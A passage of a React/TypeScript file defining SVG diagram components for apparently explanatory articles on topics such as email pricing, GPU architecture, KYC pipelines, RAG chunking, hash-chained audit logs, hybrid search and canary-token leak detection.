    "Enforce MFA",
    "IMAP/POP for other clients",
  ];
  return (
    <Frame kicker="Business email for a 10-person team · approximate annual prices" title="Email alone costs a fraction of the full suite">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={36} fill={color.ink} fontSize={24} fontFamily={sans}>
          Google Workspace Business Starter
        </text>
        <rect x={0} y={56} width={820} height={60} rx={6} fill={color.warm} />
        <text x={840} y={96} fill={color.warm} fontSize={28} fontFamily={mono}>
          ~$840 / year
        </text>
        <text x={0} y={166} fill={color.ink} fontSize={24} fontFamily={sans}>
          Zoho Mail Lite
        </text>
        <rect x={0} y={186} width={146} height={60} rx={6} fill={color.accent} />
        <text x={166} y={226} fill={color.accent} fontSize={28} fontFamily={mono}>
          ~$120–150 / year
        </text>
        <text x={0} y={300} fill={color.muted} fontSize={20} fontFamily={sans}>
          Workspace pays for Gmail, Drive, Docs, Meet and Gemini; Zoho Lite is mail, calendar, contacts and admin.
        </text>
        <text x={0} y={364} fill={color.ink} fontSize={23} fontFamily={sans}>
          The Zoho setup, in order
        </text>
        {steps.map((t, i) => (
          <g key={t}>
            <circle cx={(i % 4) * 360 + 18} cy={406 + Math.floor(i / 4) * 56} r={16} fill={color.surface} stroke={color.line} />
            <text x={(i % 4) * 360 + 18} y={412 + Math.floor(i / 4) * 56} fill={color.muted} fontSize={18} fontFamily={mono} textAnchor="middle">
              {i + 1}
            </text>
            <text x={(i % 4) * 360 + 46} y={413 + Math.floor(i / 4) * 56} fill={color.ink} fontSize={21} fontFamily={sans}>
              {t}
            </text>
          </g>
        ))}
      </svg>
    </Frame>
  );
}

/* 47. GPU organisation ----------------------------------------------------------------------------------------- */
export function FigGpuLayout() {
  const sm = (x: number, y: number) => (
    <g key={`${x}-${y}`}>
      <rect x={x} y={y} width={190} height={150} rx={10} fill={color.surface} stroke={color.line} />
      <text x={x + 12} y={y + 26} fill={color.muted} fontSize={16} fontFamily={mono}>
        SM
      </text>
      {Array.from({ length: 24 }).map((_, i) => (
        <rect
          key={i}
          x={x + 12 + (i % 8) * 21}
          y={y + 38 + Math.floor(i / 8) * 21}
          width={15}
          height={15}
          rx={2}
          fill={color.accentDim}
          stroke={color.accent}
          strokeWidth={1}
        />
      ))}
      <rect x={x + 12} y={y + 108} width={78} height={28} rx={4} fill={color.warmDim} stroke={color.warm} />
      <text x={x + 51} y={y + 127} fill={color.warm} fontSize={14} fontFamily={mono} textAnchor="middle">
        tensor
      </text>
      <rect x={x + 100} y={y + 108} width={78} height={28} rx={4} fill={color.surface} stroke={color.muted} />
      <text x={x + 139} y={y + 127} fill={color.muted} fontSize={14} fontFamily={mono} textAnchor="middle">
        RT
      </text>
    </g>
  );
  return (
    <Frame kicker="Inside a GPU · simplified" title="Thousands of small cores, and a memory system to feed them">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <rect x={0} y={0} width={880} height={360} rx={14} fill="none" stroke={color.line} strokeDasharray="8 8" />
        <text x={16} y={30} fill={color.muted} fontSize={19} fontFamily={sans}>
          processing cluster
        </text>
        {[0, 1, 2, 3].map((c) => sm(20 + c * 212, 46))}
        {[0, 1, 2, 3].map((c) => sm(20 + c * 212, 206))}
        <rect x={0} y={390} width={880} height={56} rx={10} fill={color.surface} stroke={color.line} />
        <text x={440} y={426} fill={color.ink} fontSize={22} fontFamily={sans} textAnchor="middle">
          shared L2 cache · memory controllers
        </text>
        <rect x={0} y={466} width={880} height={56} rx={10} fill={color.accentDim} stroke={color.accent} />
        <text x={440} y={502} fill={color.accent} fontSize={22} fontFamily={sans} textAnchor="middle">
          VRAM: GDDR (over 1 TB/s on high-end cards) or HBM (several TB/s)
        </text>
        <text x={930} y={70} fill={color.accent} fontSize={23} fontFamily={sans}>
          ■ cores: the arithmetic
        </text>
        <text x={930} y={120} fill={color.warm} fontSize={23} fontFamily={sans}>
          ■ tensor cores: matrix multiply-
        </text>
        <text x={958} y={150} fill={color.warm} fontSize={23} fontFamily={sans}>
          and-accumulate, for AI
        </text>
        <text x={930} y={200} fill={color.muted} fontSize={23} fontFamily={sans}>
          ■ RT cores: ray tracing
        </text>
        <text x={930} y={270} fill={color.ink} fontSize={23} fontFamily={sans}>
          Each SM also has schedulers,
        </text>
        <text x={930} y={300} fill={color.ink} fontSize={23} fontFamily={sans}>
          registers, shared memory, L1.
        </text>
        <text x={930} y={420} fill={color.ink} fontSize={23} fontFamily={sans}>
          For LLM inference, memory
        </text>
        <text x={930} y={450} fill={color.ink} fontSize={23} fontFamily={sans}>
          bandwidth, not compute, is
        </text>
        <text x={930} y={480} fill={color.ink} fontSize={23} fontFamily={sans}>
          often what limits tokens/s.
        </text>
      </svg>
    </Frame>
  );
}

/* 48. Process nodes -------------------------------------------------------------------------------------------- */
export function FigProcessNodes() {
  return (
    <Frame kicker="From the Intel 4004 to today's leading chips" title="Node names shrank 3,000×+; transistor counts grew millions×">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <Box x={0} y={20} w={430} h={150} title="1971 · Intel 4004" sub="10 µm process · ~2,300 transistors" />
        <Arrow x1={430} y1={95} x2={520} y2={95} />
        <Box
          x={520}
          y={20}
          w={500}
          h={150}
          title="Today · marketed as 3 nm"
          sub="tens of billions; largest packages 100 billion+"
          tone={color.accent}
        />
        <text x={1060} y={70} fill={color.warm} fontSize={23} fontFamily={sans}>
          "3 nm" is a generation label:
        </text>
        <text x={1060} y={102} fill={color.warm} fontSize={23} fontFamily={sans}>
          no feature is 3 nm wide.
        </text>
        <text x={1060} y={146} fill={color.muted} fontSize={20} fontFamily={sans}>
          Progress is judged by density,
        </text>
        <text x={1060} y={174} fill={color.muted} fontSize={20} fontFamily={sans}>
          performance and power.
        </text>
        <text x={0} y={250} fill={color.ink} fontSize={24} fontFamily={sans}>
          How the gate kept control of a shrinking channel
        </text>
        {[
          ["Planar", "gate on top of a flat channel", "decades"],
          ["FinFET", "channel stands up as a fin; gate on 3 sides", "from about 2011"],
          ["Gate-all-around", "nanosheets; gate wraps the channel", "2 nm-class nodes"],
        ].map(([t, d, when], i) => (
          <g key={t}>
            <rect
              x={i * 490}
              y={280}
              width={460}
              height={150}
              rx={12}
              fill={i === 2 ? color.accentDim : color.surface}
              stroke={i === 2 ? color.accent : color.line}
            />
            <text x={i * 490 + 20} y={322} fill={i === 2 ? color.accent : color.ink} fontSize={27} fontFamily={sans}>
              {t}
            </text>
            <text x={i * 490 + 20} y={360} fill={color.ink} fontSize={20} fontFamily={sans}>
              {d}
            </text>
            <text x={i * 490 + 20} y={400} fill={color.muted} fontSize={19} fontFamily={sans}>
              {when}
            </text>
          </g>
        ))}
        <text x={0} y={490} fill={color.muted} fontSize={21} fontFamily={sans}>
          Why shrinking got hard: leakage, heat per square millimetre, and variation of a few atoms.
        </text>
      </svg>
    </Frame>
  );
}

/* 49. KYC, AML, KYB, CDD --------------------------------------------------------------------------------------- */
export function FigComplianceMap() {
  return (
    <Frame kicker="Five compliance terms, one picture" title="AML is the programme; KYC and KYB sit inside it">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <rect x={0} y={0} width={1000} height={420} rx={18} fill="none" stroke={color.accent} strokeWidth={2} />
        <text x={24} y={40} fill={color.accent} fontSize={27} fontFamily={sans}>
          AML: the whole anti-money-laundering programme
        </text>
        <rect x={24} y={70} width={460} height={190} rx={14} fill={color.surface} stroke={color.line} />
        <text x={44} y={110} fill={color.ink} fontSize={26} fontFamily={sans}>
          KYC: is this person real?
        </text>
        <text x={44} y={150} fill={color.muted} fontSize={20} fontFamily={sans}>
          documents, face match, liveness,
        </text>
        <text x={44} y={178} fill={color.muted} fontSize={20} fontFamily={sans}>
          data checks
        </text>
        <rect x={510} y={70} width={466} height={190} rx={14} fill={color.surface} stroke={color.line} />
        <text x={530} y={110} fill={color.ink} fontSize={26} fontFamily={sans}>
          KYB: is this business real,
        </text>
        <text x={530} y={142} fill={color.ink} fontSize={26} fontFamily={sans}>
          and who owns it?
        </text>
        <text x={530} y={182} fill={color.muted} fontSize={20} fontFamily={sans}>
          registry checks, beneficial owners
        </text>
        {["sanctions, PEP and adverse-media screening", "transaction monitoring", "suspicious activity reports", "records, training, audits"].map(
          (t, i) => (
            <text key={t} x={44 + (i % 2) * 480} y={312 + Math.floor(i / 2) * 40} fill={color.ink} fontSize={21} fontFamily={sans}>
              · {t}
            </text>
          )
        )}
        <text x={1040} y={40} fill={color.ink} fontSize={24} fontFamily={sans}>
          How deep, by risk
        </text>
        {[
          ["Simplified", "low risk, where allowed", color.muted],
          ["CDD", "the standard level", color.ink],
          ["EDD", "PEPs, high-risk countries: deeper checks", color.warm],
        ].map(([t, d, tone], i) => (
          <g key={t}>
            <rect x={1040} y={70 + i * 118} width={410} height={100} rx={12} fill={color.surface} stroke={tone} strokeWidth={2} />
            <text x={1060} y={108 + i * 118} fill={tone} fontSize={25} fontFamily={sans}>
              {t}
            </text>
            <text x={1060} y={142 + i * 118} fill={color.muted} fontSize={17} fontFamily={sans}>
              {d.length > 40 ? d.slice(0, 38) + "…" : d}
            </text>
          </g>
        ))}
        <text x={0} y={490} fill={color.muted} fontSize={21} fontFamily={sans}>
          AI helps with OCR, face matching, fuzzy name matching and summarising media; thresholds and decisions stay deterministic.
        </text>
      </svg>
    </Frame>
  );
}

/* 50. RAG chunking --------------------------------------------------------------------------------------------- */
export function FigChunking() {
  const doc = [
    "# Refund policy",
    "## Eligibility",
    "Orders over $50 qualify.",
    "## Time limits",
    "The limit is 30 days.",
    "## Exceptions",
    "Digital goods: no refunds.",
  ];
  const col = (x: number, title: string, chunks: [number, number, string, string][], note: string, tone: string) => (
    <g>
      <text x={x} y={30} fill={tone} fontSize={24} fontFamily={sans}>
        {title}
      </text>
      {doc.map((l, i) => (
        <text key={l} x={x + 24} y={88 + i * 50} fill={l.startsWith("#") ? color.ink : color.muted} fontSize={21} fontFamily={mono}>
          {l}
        </text>
      ))}
      {chunks.map(([a, b, c, label], i) => (
        <g key={i}>
          <rect
            x={x + 8}
            y={62 + a * 50}
            width={600}
            height={(b - a) * 50}
            rx={8}
            fill="none"
            stroke={c}
            strokeWidth={2.5}
            strokeDasharray={i % 2 ? "8 6" : "none"}
          />
          <text x={x + 620} y={92 + a * 50} fill={c} fontSize={18} fontFamily={sans}>
            {label}
          </text>
        </g>
      ))}
      <text x={x} y={430} fill={color.muted} fontSize={20} fontFamily={sans}>
        {note}
      </text>
    </g>
  );
  return (
    <Frame kicker="Splitting a document for RAG · the same policy two ways" title="Split by structure, and keep the heading in every chunk">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {col(
          0,
          "Fixed size with overlap",
          [
            [0, 3, color.warm, "1"],
            [2, 5, color.warm, "2"],
            [4, 7, color.warm, "3"],
          ],
          '"The limit is 30 days": the limit for what?',
          color.warm
        )}
        {col(
          760,
          "By heading, heading kept",
          [
            [1, 3, color.accent, "1"],
            [3, 5, color.accent, "2"],
            [5, 7, color.accent, "3"],
          ],
          "each chunk carries its heading and the title",
          color.accent
        )}
        <text x={0} y={500} fill={color.muted} fontSize={21} fontFamily={sans}>
          Fixed size still has a place for unstructured text. Choose the size by measuring recall@k on your own questions.
        </text>
      </svg>
    </Frame>
  );
}

/* 51. LiteLLM compression loop -------------------------------------------------------------------------------- */
export function FigCompressionLoop() {
  const steps: [string, string, string][] = [
    ["1", "Tool returns a JIRA issue", color.ink],
    ["2", "Gateway compresses it to <<ccr:HASH>>", color.ink],
    ["3", "Model calls headroom_retrieve", color.ink],
    ["4", "Retrieved text compressed again, same HASH", color.warm],
    ["5", "Model retrieves again, loops or answers empty", color.warm],
  ];
  return (
    <Frame kicker="LiteLLM context compression · client-side tool loops (PR #38591, merged)" title="Retrieved content must never be compressed again">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {steps.map(([n, t, tone], i) => (
          <g key={n}>
            <rect
              x={0}
              y={i * 86}
              width={760}
              height={68}
              rx={10}
              fill={color.surface}
              stroke={tone === color.warm ? color.warm : color.line}
              strokeWidth={2}
            />
            <text x={24} y={i * 86 + 44} fill={tone} fontSize={24} fontFamily={mono}>
              {n}
            </text>
            <text x={64} y={i * 86 + 44} fill={tone} fontSize={23} fontFamily={sans}>
              {t}
            </text>
          </g>
        ))}
        <path d="M 760 380 L 820 380 L 820 206 L 776 206" fill="none" stroke={color.warm} strokeWidth={2.5} />
        <polygon points="764,206 780,197 780,215" fill={color.warm} />
        <text x={836} y={300} fill={color.warm} fontSize={20} fontFamily={sans}>
          the loop
        </text>
        <rect x={930} y={0} width={520} height={420} rx={14} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={954} y={44} fill={color.accent} fontSize={26} fontFamily={sans}>
          The fix
        </text>
        {[
          "Recognise retrieve results by name:",
          "headroom_retrieve or",
          "mcp__server__headroom_retrieve",
          "",
          "Truncated name? Match the",
          "tool-call id instead",
          "",
          "Reuse the protected-row path:",
          "everything else still compresses",
        ].map((t, i) => (
          <text
            key={i}
            x={954}
            y={92 + i * 34}
            fill={t.startsWith("headroom") || t.startsWith("mcp") ? color.ink : color.ink}
            fontSize={21}
            fontFamily={t.includes("headroom") ? mono : sans}
          >
            {t}
          </text>
        ))}
        <text x={0} y={500} fill={color.muted} fontSize={21} fontFamily={sans}>
          It only happened when the client (such as Claude Code) runs the tool loop: each request looks new to the gateway.
        </text>
      </svg>
    </Frame>
  );
}

/* 52. KYC pipeline stages ------------------------------------------------------------------------------------- */
export function FigKycStages() {
  const stages: [string, string, string][] = [
    ["Capture", "Is the photo usable?", "glare, blur, cropping"],
    ["Detect + classify", "Which document is this?", "rare or new versions"],
    ["OCR + MRZ", "What does it say? Consistent?", "non-Latin scripts, worn cards"],
    ["Authenticity", "Is the document genuine?", "good-quality forgeries"],
    ["Face match", "Is it the same person?", "threshold, ageing, quality"],
    ["Liveness", "Is a live person present?", "masks, replays, injected deepfakes"],
  ];
  return (
    <Frame kicker="Online identity verification · six stages and a decision" title="What each KYC stage answers, and where it fails">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {stages.map(([t, q, f], i) => {
          const x = (i % 3) * 400;
          const y = Math.floor(i / 3) * 220;
          return (
            <g key={t}>
              <rect x={x} y={y} width={370} height={190} rx={14} fill={color.surface} stroke={color.line} />
              <text x={x + 20} y={y + 40} fill={color.muted} fontSize={20} fontFamily={mono}>
                {i + 1}
              </text>
              <text x={x + 54} y={y + 40} fill={color.ink} fontSize={27} fontFamily={sans}>
                {t}
              </text>
              <text x={x + 20} y={y + 92} fill={color.accent} fontSize={21} fontFamily={sans}>
                {q}
              </text>
              <text x={x + 20} y={y + 134} fill={color.muted} fontSize={18} fontFamily={sans}>
                fails on
              </text>
              <text x={x + 20} y={y + 162} fill={color.warm} fontSize={20} fontFamily={sans}>
                {f}
              </text>
            </g>
          );
        })}
        <rect x={1220} y={0} width={236} height={410} rx={14} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={1338} y={50} fill={color.accent} fontSize={27} fontFamily={sans} textAnchor="middle">
          Decision
        </text>
        {["combines all six", "every rejection", "has a reason", "thresholds are", "business choices"].map((t, i) => (
          <text
            key={t}
            x={1338}
            y={110 + i * 40 + (i > 0 ? 20 : 0) + (i > 2 ? 20 : 0)}
            fill={color.ink}
            fontSize={21}
            fontFamily={sans}
            textAnchor="middle"
          >
            {t}
          </text>
        ))}
        <text x={0} y={490} fill={color.muted} fontSize={21} fontFamily={sans}>
          Most failures start at capture: a bad photo makes every later stage less reliable.
        </text>
      </svg>
    </Frame>
  );
}

/* 53. Hash chain ----------------------------------------------------------------------------------------------- */
export function FigHashChain() {
  const entries = ["entry 1", "entry 2", "entry 3", "entry 4"];
  return (
    <Frame
      kicker="Tamper-evident audit log for AI agents · Cuttlefish TrustGraph"
      title="Each entry hashes the one before; one edit breaks every link after"
    >
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {entries.map((e, i) => {
          const x = i * 360;
          const bad = i === 1;
          return (
            <g key={e}>
              <rect x={x} y={20} width={300} height={170} rx={12} fill={color.surface} stroke={bad ? color.warm : color.line} strokeWidth={2} />
              <text x={x + 20} y={58} fill={bad ? color.warm : color.ink} fontSize={25} fontFamily={sans}>
                {bad ? "entry 2 (edited)" : e}
              </text>
              <text x={x + 20} y={100} fill={color.muted} fontSize={18} fontFamily={mono}>
                previous_hash
              </text>
              <text x={x + 20} y={130} fill={color.muted} fontSize={18} fontFamily={mono}>
                action, recorded_at
              </text>
              <text x={x + 20} y={168} fill={bad ? color.warm : color.accent} fontSize={18} fontFamily={mono}>
                current_hash
              </text>
              {i < entries.length - 1 && <Arrow x1={x + 300} y1={105} x2={x + 360} y2={105} tone={i >= 1 ? color.warm : color.faint} />}
            </g>
          );
        })}
        <text x={0} y={240} fill={color.ink} fontSize={23} fontFamily={sans}>
          verify() recomputes every hash: it returns 2, the first line that doesn't match.
        </text>
        <text x={0} y={300} fill={color.ink} fontSize={24} fontFamily={sans}>
          Three bugs found in review
        </text>
        {[
          ["Hash included time.time(), never stored", "nothing could ever be verified", "hash exactly what you store"],
          ["Parallel agents read the same head", "the chain forked", "lock read-head-and-append"],
          ['"Most recent" stopped reading early', "returned the oldest entries", "keep the last N while reading all"],
        ].map(([bug, effect, fix], i) => (
          <g key={bug}>
            <text x={0} y={344 + i * 46} fill={color.warm} fontSize={21} fontFamily={sans}>
              {bug}
            </text>
            <text x={520} y={344 + i * 46} fill={color.muted} fontSize={21} fontFamily={sans}>
              {effect}
            </text>
            <text x={900} y={344 + i * 46} fill={color.accent} fontSize={21} fontFamily={sans}>
              fix: {fix}
            </text>
          </g>
        ))}
        <text x={0} y={510} fill={color.muted} fontSize={20} fontFamily={sans}>
          Tested: 20 concurrent appends verify; editing one score makes the verifier report that exact line.
        </text>
      </svg>
    </Frame>
  );
}

/* 54. ID photo preprocessing ----------------------------------------------------------------------------------- */
export function FigIdPreprocess() {
  return (
    <Frame kicker="Before OCR on a phone photo of an ID card · OpenCV" title="Find the card, flatten it, then reject blur and glare">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <polygon points="40,90 300,50 330,220 60,250" fill={color.paper} opacity={0.9} />
        <text x={185} y={290} fill={color.muted} fontSize={20} fontFamily={sans} textAnchor="middle">
          tilted photo
        </text>
        {[
          [40, 90],
          [300, 50],
          [330, 220],
          [60, 250],
        ].map(([x, y]) => (
          <circle key={x} cx={x} cy={y} r={9} fill={color.accent} />
        ))}
        <Arrow x1={360} y1={150} x2={450} y2={150} label="4 corners" />
        <rect x={470} y={60} width={340} height={214} rx={14} fill={color.paper} />
        <text x={640} y={300} fill={color.muted} fontSize={20} fontFamily={sans} textAnchor="middle">
          856 × 540 px (ID-1, 85.6 × 54 mm)
        </text>
        <Arrow x1={830} y1={150} x2={910} y2={150} />
        <rect x={930} y={40} width={520} height={110} rx={12} fill={color.surface} stroke={color.accent} />
        <text x={950} y={80} fill={color.accent} fontSize={23} fontFamily={sans}>
          Sharpness: variance of the Laplacian
        </text>
        <text x={950} y={120} fill={color.ink} fontSize={21} fontFamily={mono}>
          sharp card ≈ 237 · blurred ≈ 0.4
        </text>
        <rect x={930} y={170} width={520} height={110} rx={12} fill={color.surface} stroke={color.warm} />
        <text x={950} y={210} fill={color.warm} fontSize={23} fontFamily={sans}>
          Glare: share of near-white pixels
        </text>
        <text x={950} y={250} fill={color.ink} fontSize={21} fontFamily={sans}>
          check it per field, not per card
        </text>
        <text x={0} y={380} fill={color.ink} fontSize={23} fontFamily={sans}>
          Finding the card: blur, Canny edges, approxPolyDP to four points, and at least 20% of the frame
        </text>
        <text x={0} y={420} fill={color.muted} fontSize={21} fontFamily={sans}>
          (so the small photo printed on the card isn't mistaken for the card).
        </text>
        <text x={0} y={490} fill={color.muted} fontSize={21} fontFamily={sans}>
          Set the sharpness threshold from your own labelled captures: it depends on camera and resolution.
        </text>
      </svg>
    </Frame>
  );
}

/* 55. Face match threshold (schematic) ------------------------------------------------------------------------ */
export function FigFaceThreshold() {
  const curve = (mu: number, sd: number) =>
    Array.from({ length: 121 }, (_, i) => {
      const x = i / 120;
      const y = Math.exp(-((x - mu) ** 2) / (2 * sd * sd));
      return [60 + x * 1300, 400 - y * 300];
    });
  const path = (pts: number[][]) => "M " + pts.map(([x, y]) => `${x.toFixed(1)} ${y.toFixed(1)}`).join(" L ");
  const imp = curve(0.32, 0.1);
  const gen = curve(0.72, 0.1);
  const T = 60 + 0.56 * 1300;
  const area = (pts: number[][], from: number, to: number) => {
    const sel = pts.filter(([x]) => x >= from && x <= to);
    return `M ${sel[0][0]} 400 L ` + sel.map(([x, y]) => `${x.toFixed(1)} ${y.toFixed(1)}`).join(" L ") + ` L ${sel[sel.length - 1][0]} 400 Z`;
  };
  return (
    <Frame kicker="Face verification · schematic score distributions" title="Every threshold trades false matches for false non-matches">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <rect x={T - 90} y={80} width={90} height={320} fill={color.surface} opacity={0.9} />
        <text x={T - 45} y={456} fill={color.muted} fontSize={18} fontFamily={sans} textAnchor="middle">
          review band
        </text>
        <path d={area(imp, T, 1400)} fill={color.warm} opacity={0.55} />
        <path d={area(gen, 0, T)} fill={color.warm} opacity={0.55} />
        <path d={path(imp)} fill="none" stroke={color.muted} strokeWidth={3} />
        <path d={path(gen)} fill="none" stroke={color.accent} strokeWidth={3} />
        <line x1={T} x2={T} y1={60} y2={410} stroke={color.ink} strokeWidth={2} strokeDasharray="8 6" />
        <text x={T + 12} y={60} fill={color.ink} fontSize={21} fontFamily={sans}>
          threshold
        </text>
        <line x1={60} x2={1360} y1={400} y2={400} stroke={color.line} />
        <text x={60 + 0.32 * 1300} y={430} fill={color.muted} fontSize={21} fontFamily={sans} textAnchor="middle">
          impostor pairs
        </text>
        <text x={60 + 0.72 * 1300} y={430} fill={color.accent} fontSize={21} fontFamily={sans} textAnchor="middle">
          genuine pairs
        </text>
        <text x={1360} y={430} fill={color.muted} fontSize={18} fontFamily={sans} textAnchor="end">
          similarity →
        </text>
        <text x={60} y={490} fill={color.warm} fontSize={22} fontFamily={sans}>
          Shaded right of the line: impostors accepted (FMR). Shaded left: real people rejected (FNMR).
        </text>
        <text x={60} y={530} fill={color.muted} fontSize={20} fontFamily={sans}>
          Fix the costly rate first (often FMR), from your own genuine and impostor pairs; a better model moves both curves apart.
        </text>
      </svg>
    </Frame>
  );
}

/* 56. RRF ------------------------------------------------------------------------------------------------------ */
export function FigRrf() {
  const list = (x: number, title: string, items: string[], tone: string) => (
    <g>
      <text x={x} y={30} fill={tone} fontSize={23} fontFamily={sans}>
        {title}
      </text>
      {items.map((d, i) => (
        <g key={d}>
          <rect
            x={x}
            y={50 + i * 62}
            width={300}
            height={50}
            rx={8}
            fill={d === "inv-20931" ? color.accentDim : color.surface}
            stroke={d === "inv-20931" ? color.accent : color.line}
          />
          <text x={x + 16} y={82 + i * 62} fill={color.muted} fontSize={18} fontFamily={mono}>
            {i + 1}
          </text>
          <text x={x + 48} y={82 + i * 62} fill={color.ink} fontSize={21} fontFamily={mono}>
            {d}
          </text>
        </g>
      ))}
    </g>
  );
  const fused: [string, string][] = [
    ["disputes", "1/62 + 1/61 = 0.0325"],
    ["inv-20931", "1/61 + 1/64 = 0.0320"],
    ["refunds", "1/62 = 0.0161"],
    ["shipping", "1/63 = 0.0159"],
  ];
  return (
    <Frame kicker='Hybrid search · query "INV-20931 dispute" · RRF, k = 60' title="Ranks, not scores: the exact invoice climbs from 4th to 2nd">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {list(0, "BM25", ["inv-20931", "disputes"], color.warm)}
        {list(360, "Vectors", ["disputes", "refunds", "shipping", "inv-20931"], color.muted)}
        <Arrow x1={690} y1={170} x2={760} y2={170} />
        <text x={780} y={30} fill={color.accent} fontSize={23} fontFamily={sans}>
          Fused: 1 / (60 + rank), summed per document
        </text>
        {fused.map(([d, sc], i) => (
          <g key={d}>
            <rect
              x={780}
              y={50 + i * 62}
              width={660}
              height={50}
              rx={8}
              fill={d === "inv-20931" ? color.accentDim : color.surface}
              stroke={d === "inv-20931" ? color.accent : color.line}
            />
            <text x={796} y={82 + i * 62} fill={color.muted} fontSize={18} fontFamily={mono}>
              {i + 1}
            </text>
            <text x={828} y={82 + i * 62} fill={color.ink} fontSize={21} fontFamily={mono}>
              {d}
            </text>
            <text x={1424} y={82 + i * 62} fill={color.muted} fontSize={19} fontFamily={mono} textAnchor="end">
              {sc}
            </text>
          </g>
        ))}
        <text x={0} y={380} fill={color.ink} fontSize={23} fontFamily={sans}>
          Embeddings ranked the exact invoice last; BM25 found it first. Agreement wins: the dispute
        </text>
        <text x={0} y={414} fill={color.ink} fontSize={23} fontFamily={sans}>
          guide ranked well in both lists, so it stays on top.
        </text>
        <text x={0} y={480} fill={color.muted} fontSize={21} fontFamily={sans}>
          No score normalisation, no training. Retrieve 20–50 per retriever, fuse, then keep the top 5–10.
        </text>
      </svg>
    </Frame>
  );
}

/* 57. Agent tool errors ---------------------------------------------------------------------------------------- */
export function FigToolErrors() {
  return (
    <Frame kicker="NanoClaw · scheduled tasks across sessions (PR #3068)" title="An agent acts on what an error implies, so say where things are">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={30} fill={color.warm} fontSize={23} fontFamily={sans}>
          Before
        </text>
        <Box x={0} y={50} w={300} h={90} title='"task not found"' tone={color.warm} />
        <Arrow x1={300} y1={95} x2={370} y2={95} />
        <Box x={370} y={50} w={330} h={90} title="Agent concludes" sub="the task was deleted" />
        <Arrow x1={700} y1={95} x2={770} y2={95} />
        <Box x={770} y={50} w={330} h={90} title="Creates a duplicate" tone={color.warm} />
        <text x={0} y={210} fill={color.accent} fontSize={23} fontFamily={sans}>
          After
        </text>
        <rect x={0} y={230} width={700} height={110} rx={12} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={20} y={272} fill={color.ink} fontSize={22} fontFamily={sans}>
          Not in this session: it's in another session,
        </text>
        <text x={20} y={308} fill={color.ink} fontSize={22} fontFamily={sans}>
          names its messaging group and status
        </text>
        <Arrow x1={700} y1={285} x2={770} y2={285} />
        <Box x={770} y={240} w={330} h={90} title="Agent uses it" sub="no duplicate" tone={color.accent} />
        <text x={0} y={400} fill={color.ink} fontSize={23} fontFamily={sans}>
          Rules for tool errors an LLM reads
        </text>
        {[
          "say why, not just what",
          "say what to do next",
          "close the believable wrong conclusion",
          "tool failures ≠ protocol errors",
          "don't leak internals",
          "hide tools the role can't use",
        ].map((t, i) => (
          <text key={t} x={(i % 3) * 480} y={444 + Math.floor(i / 3) * 40} fill={color.muted} fontSize={21} fontFamily={sans}>
            · {t}
          </text>
        ))}
      </svg>
    </Frame>
  );
}

/* 58. Canary tokens -------------------------------------------------------------------------------------------- */
export function FigCanary() {
  return (
    <Frame kicker="Detecting system prompt leaks in LLM apps" title="A canary in the prompt, checked on every way out">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <Box x={0} y={60} w={300} h={120} title="System prompt" sub="cnry-3f9a1c0e7b2d4a61" />
        <Arrow x1={300} y1={120} x2={360} y2={120} />
        <Box x={360} y={60} w={220} h={120} title="Model" />
        <Arrow x1={580} y1={100} x2={660} y2={50} />
        <Arrow x1={580} y1={140} x2={660} y2={190} />
        <Box x={660} y={10} w={280} h={80} title="Reply text" />
        <Box x={660} y={150} w={280} h={80} title="Tool call arguments" tone={color.warm} />
        <Arrow x1={940} y1={50} x2={1010} y2={100} />
        <Arrow x1={940} y1={190} x2={1010} y2={140} />
        <rect x={1010} y={50} width={440} height={140} rx={12} fill={color.surface} stroke={color.accent} strokeWidth={2} />
        <text x={1030} y={90} fill={color.accent} fontSize={23} fontFamily={sans}>
          Check before anything runs
        </text>
        <text x={1030} y={126} fill={color.ink} fontSize={20} fontFamily={sans}>
          normalise case and punctuation,
        </text>
        <text x={1030} y={156} fill={color.ink} fontSize={20} fontFamily={sans}>
          try simple encodings (base64)
        </text>
        <text x={1030} y={250} fill={color.warm} fontSize={22} fontFamily={sans}>
          Hit: block · log · rotate
        </text>
        <text x={0} y={330} fill={color.ink} fontSize={23} fontFamily={sans}>
          What it can't see
        </text>
        {["a paraphrase of the instructions", "the canary inside a larger encoded block", "data exfiltration that never mentions the prompt"].map(
          (t, i) => (
            <text key={t} x={0} y={372 + i * 38} fill={color.muted} fontSize={21} fontFamily={sans}>
              · {t}
            </text>
          )
        )}
        <text x={0} y={520} fill={color.ink} fontSize={22} fontFamily={sans}>
          A detector, not a defence: it tells you an injection worked.
        </text>
      </svg>
    </Frame>
  );
}

/* 59. Free tiers (schematic) ----------------------------------------------------------------------------------- */
export function FigFreeTiers() {
  const blips = [40, 180, 200, 520, 860, 880, 900, 1150];
  return (
    <Frame
      kicker="Why platforms can afford free tiers · schematic, one day of a small app"
      title="Rent execution, not a machine, and idle costs almost nothing"
    >
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={36} fill={color.ink} fontSize={24} fontFamily={sans}>
          A VPS
        </text>
        <text x={0} y={66} fill={color.muted} fontSize={19} fontFamily={sans}>
          CPU and memory reserved
        </text>
        <text x={0} y={92} fill={color.muted} fontSize={19} fontFamily={sans}>
          around the clock
        </text>
        <rect x={420} y={20} width={1030} height={56} rx={6} fill={color.warm} />
        <text x={0} y={176} fill={color.ink} fontSize={24} fontFamily={sans}>
          A modern platform
        </text>
        <text x={0} y={206} fill={color.muted} fontSize={19} fontFamily={sans}>
          compute only while
        </text>
        <text x={0} y={232} fill={color.muted} fontSize={19} fontFamily={sans}>
          handling a request
        </text>
        <rect x={420} y={160} width={1030} height={56} rx={6} fill={color.surface} stroke={color.line} />
        {blips.map((x) => (
          <rect key={x} x={420 + x * 0.88} y={160} width={14} height={56} fill={color.accent} />
        ))}
